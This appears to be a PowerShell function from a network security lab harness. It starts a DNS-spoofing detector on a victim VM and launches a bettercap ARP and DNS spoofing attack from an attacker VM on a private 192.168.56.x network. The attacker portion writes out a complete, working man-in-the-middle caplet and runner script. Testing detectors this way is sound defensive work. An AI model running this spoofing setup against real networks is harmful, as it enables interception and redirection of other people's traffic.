function Start-DnsAttackAndSensor {
    $victimCmd = @'
set -e
sudo systemctl stop mitm-dns-sensor.service 2>/dev/null || true
sudo systemctl reset-failed mitm-dns-sensor.service 2>/dev/null || true
sudo rm -f /tmp/mitm-dns-lab/detector.log
sudo systemd-run --unit=mitm-dns-sensor \
    --working-directory=/tmp/mitm-dns-lab \
    --setenv=PYTHONPATH=/tmp/mitm-dns-lab \
    --property=StandardOutput=file:/tmp/mitm-dns-lab/detector.log \
    --property=StandardError=file:/tmp/mitm-dns-lab/detector.log \
    /usr/bin/python3 -u -c "import scapy.all as s; s.conf.iface='enp0s8'; import prueba_dns; prueba_dns.main()"
sleep 2
sudo systemctl is-active --quiet mitm-dns-sensor.service
echo SENSOR_RUNNING
'@

    $victimRes = Invoke-LabSsh -Machine 'victim' -Command $victimCmd -TimeoutSeconds 30
    if ($victimRes -notmatch 'SENSOR_RUNNING') {
        throw "Failed to start prueba_dns.py on victim: $victimRes"
    }
    Write-Log 'Detector sensor (prueba_dns.py) running on victim' 'PASS'

    $attackerCmd = @'
set -e
sudo systemctl stop mitm-dns-attack.service 2>/dev/null || true
sudo systemctl reset-failed mitm-dns-attack.service 2>/dev/null || true
sudo sysctl -w net.ipv4.ip_forward=1 >/dev/null
ping -c 1 -W 2 192.168.56.1 >/dev/null 2>&1 || true
ping -c 1 -W 2 192.168.56.10 >/dev/null 2>&1 || true
cat <<'CAPLET' > /tmp/mitm-dns-spoof.cap
net.probe on
sleep 2
set arp.spoof.fullduplex true
set arp.spoof.internal true
set arp.spoof.targets 192.168.56.10
arp.spoof on
set dns.spoof.all true
set dns.spoof.domains example.test
set dns.spoof.address 192.168.56.20
dns.spoof on
CAPLET
cat <<'RUNNER' > /tmp/run-bettercap-dns.sh
#!/bin/sh
BCAP_BIN=$(command -v bettercap)
exec sh -c "sleep 3600 | $BCAP_BIN -iface eth1 -gateway-override 192.168.56.1 -caplet /tmp/mitm-dns-spoof.cap -no-colors -no-history"
RUNNER
chmod +x /tmp/run-bettercap-dns.sh
sudo rm -f /tmp/bettercap-dns.log
sudo systemd-run --unit=mitm-dns-attack \
    --property=StandardOutput=file:/tmp/bettercap-dns.log \
    --property=StandardError=file:/tmp/bettercap-dns.log \
    /tmp/run-bettercap-dns.sh
sleep 4
sudo systemctl is-active --quiet mitm-dns-attack.service
echo ATTACK_RUNNING
'@

    $attackerRes = Invoke-LabSsh -Machine 'attacker' -Command $attackerCmd -TimeoutSeconds 30
    if ($attackerRes -notmatch 'ATTACK_RUNNING') {
        throw "Failed to start bettercap on attacker: $attackerRes"
    }
    Write-Log 'DNS + ARP spoofing active on attacker (example.test -> 192.168.56.20)' 'PASS'
}
